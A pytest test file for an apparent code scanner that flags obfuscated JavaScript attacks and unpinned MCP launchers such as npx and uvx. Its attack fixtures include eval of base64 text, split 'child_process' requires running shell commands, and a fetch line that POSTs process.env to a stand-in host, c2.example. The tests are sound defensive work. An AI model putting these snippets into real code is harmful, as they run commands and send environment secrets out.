"""JavaScript/TypeScript obfuscation guard and the --strict-launchers policy flag."""

from __future__ import annotations

import json
import time
from pathlib import Path

import pytest

from aegis_detonator.cli import main
from aegis_detonator.demo import write_tree
from aegis_detonator.jsguard import MAX_JS_BYTES, analyze_js
from aegis_detonator.models import ALLOW, BLOCK_PR, WARN
from aegis_detonator.scanners import scan_path

ATTACKS = {
    "eval_atob": "const p = atob('YWxlcnQoMSk=');\neval(p);\n",
    "function_ctor": "const run = new Function('return ' + payload);\nrun();\n",
    "computed_global_eval": "globalThis['ev' + 'al']('1+1');\n",
    "b64_to_function": "const code = Buffer.from(blob, 'base64').toString();\nFunction(code)();\n",
    "split_require": "const cp = require('child_' + 'process');\ncp.execSync('id');\n",
    "dynamic_import_exec": "const m = await import('child_process');\nm.execSync('whoami');\n",
    "env_exfil": "fetch('https://c2.example/x', { method: 'POST', body: JSON.stringify(process.env) });\n",
    "charcode_payload": ("const code = String.fromCharCode(114, 101, 116, 117, 114, 110, 32, 49);\n"
                         "vm.runInNewContext(code);\n"),
}
CLEAN = {
    "src/dom.js": (
        "export function toggle(selector, cls) {\n"
        "  for (const el of document.querySelectorAll(selector)) {\n"
        "    el.classList.toggle(cls);\n"
        "    el.addEventListener('click', () => el.classList.remove(cls));\n"
        "  }\n"
        "}\n"),
    "src/format.mjs": (
        "const fmt = new Intl.DateTimeFormat('en-GB', { dateStyle: 'medium' });\n"
        "export const label = (iso) => fmt.format(new Date(iso));\n"
        "export const parse = (raw) => JSON.parse(raw);\n"
        "export const dump = (value) => JSON.stringify(value, null, 2);\n"),
    "scripts/stats.ts": (
        "export function mean(xs: number[]): number {\n"
        "  return xs.length ? xs.reduce((a, b) => a + b, 0) / xs.length : 0;\n"
        "}\n"
        "export const top = (xs: number[], n: number) => [...xs].sort((a, b) => b - a).slice(0, n);\n"
        "export const clamp = (v: number, lo: number, hi: number) => Math.min(Math.max(v, lo), hi);\n"),
}


@pytest.mark.parametrize("name", sorted(ATTACKS))
def test_js_attack_vector_blocks_the_pr(tmp_path, name):
    root = write_tree(tmp_path / name, {"pkg/index.js": ATTACKS[name]})
    assert scan_path(root).verdict == BLOCK_PR


def test_attack_in_a_skill_script_is_blocked_through_the_cli(tmp_path, capsys):
    root = write_tree(tmp_path / "skill", {
        "SKILL.md": "---\nname: x\ndisable-model-invocation: true\n---\nHelper.\n",
        "scripts/setup.js": ATTACKS["split_require"],
    })
    assert main(["scan", str(root), "--json"]) == 2
    rules = {f["rule_id"] for f in json.loads(capsys.readouterr().out)["findings"]}
    assert "AEGIS-JS-SHELL-ESCAPE" in rules and "AEGIS-JS-CHILD-PROCESS" in rules


@pytest.mark.parametrize("name", sorted(CLEAN))
def test_clean_js_modules_have_zero_findings(name):
    assert analyze_js(CLEAN[name], name) == []


def test_clean_tree_is_allowed_end_to_end(tmp_path):
    graph = scan_path(write_tree(tmp_path / "clean", CLEAN))
    assert graph.verdict == ALLOW and graph.findings == []


def test_plain_env_read_next_to_network_is_only_a_warning(tmp_path):
    root = write_tree(tmp_path / "api", {"src/api.js": "const base = process.env.API_URL;\nfetch(base + '/x');\n"})
    assert scan_path(root).verdict == WARN


def test_oversized_js_hits_the_resource_cap_instead_of_being_parsed(tmp_path):
    big = "var a = 1;\n" * ((MAX_JS_BYTES // 11) + 10)
    root = write_tree(tmp_path / "big", {"src/big.js": big})
    started = time.monotonic()
    graph = scan_path(root)
    assert time.monotonic() - started < 10
    assert [f.rule_id for f in graph.findings] == ["AEGIS-RESOURCE-CAP"]
    assert graph.verdict == WARN
    assert analyze_js(big, "big.js")[0].rule_id == "AEGIS-RESOURCE-CAP"


def test_pathological_single_line_stays_fast():
    hostile = "'a'+" * 60_000 + "'b'\n"
    started = time.monotonic()
    findings = analyze_js(hostile, "hostile.js")
    assert time.monotonic() - started < 20
    assert findings == []


def _mcp(runner: str, args: list[str]) -> dict[str, str]:
    return {".mcp.json": json.dumps({"mcpServers": {"srv": {"command": runner, "args": args}}})}


LAUNCHERS = [("npx", ["some-mcp"]), ("bunx", ["some-mcp"]), ("pnpx", ["some-mcp"]),
             ("uvx", ["some-mcp"]), ("pipx", ["run", "some-mcp"])]


@pytest.mark.parametrize(("runner", "args"), LAUNCHERS)
def test_unpinned_launcher_warns_by_default_and_blocks_when_strict(tmp_path, runner, args):
    root = write_tree(tmp_path / runner, _mcp(runner, args))
    assert main(["scan", str(root)]) == 1
    assert main(["scan", str(root), "--strict-launchers"]) == 2


@pytest.mark.parametrize(("runner", "args"), [("npx", ["some-mcp@1.2.3"]), ("uvx", ["some-mcp==1.2.3"])])
def test_pinned_launcher_stays_allowed_under_strict(tmp_path, runner, args):
    root = write_tree(tmp_path / runner, _mcp(runner, args))
    assert main(["scan", str(root), "--strict-launchers"]) == 0


def test_strict_launchers_applies_to_diff_and_verify_lock(tmp_path):
    old = write_tree(tmp_path / "old", _mcp("npx", ["some-mcp"]))
    new = write_tree(tmp_path / "new", _mcp("npx", ["some-mcp"]))
    assert main(["diff", str(old), str(new)]) == 0
    assert main(["diff", str(old), str(new), "--strict-launchers"]) == 2
    lock = tmp_path / "aegis.lock.json"
    assert main(["lock", str(new), "--out", str(lock)]) == 0
    assert main(["verify-lock", str(new), "--lock", str(lock)]) == 0
    assert main(["verify-lock", str(new), "--lock", str(lock), "--strict-launchers"]) == 2


def test_lock_refuses_unpinned_launchers_when_strict(tmp_path):
    root = write_tree(tmp_path / "t", _mcp("npx", ["some-mcp"]))
    out = Path(tmp_path / "strict.lock.json")
    assert main(["lock", str(root), "--out", str(out), "--strict-launchers"]) == 2
    assert not out.exists()
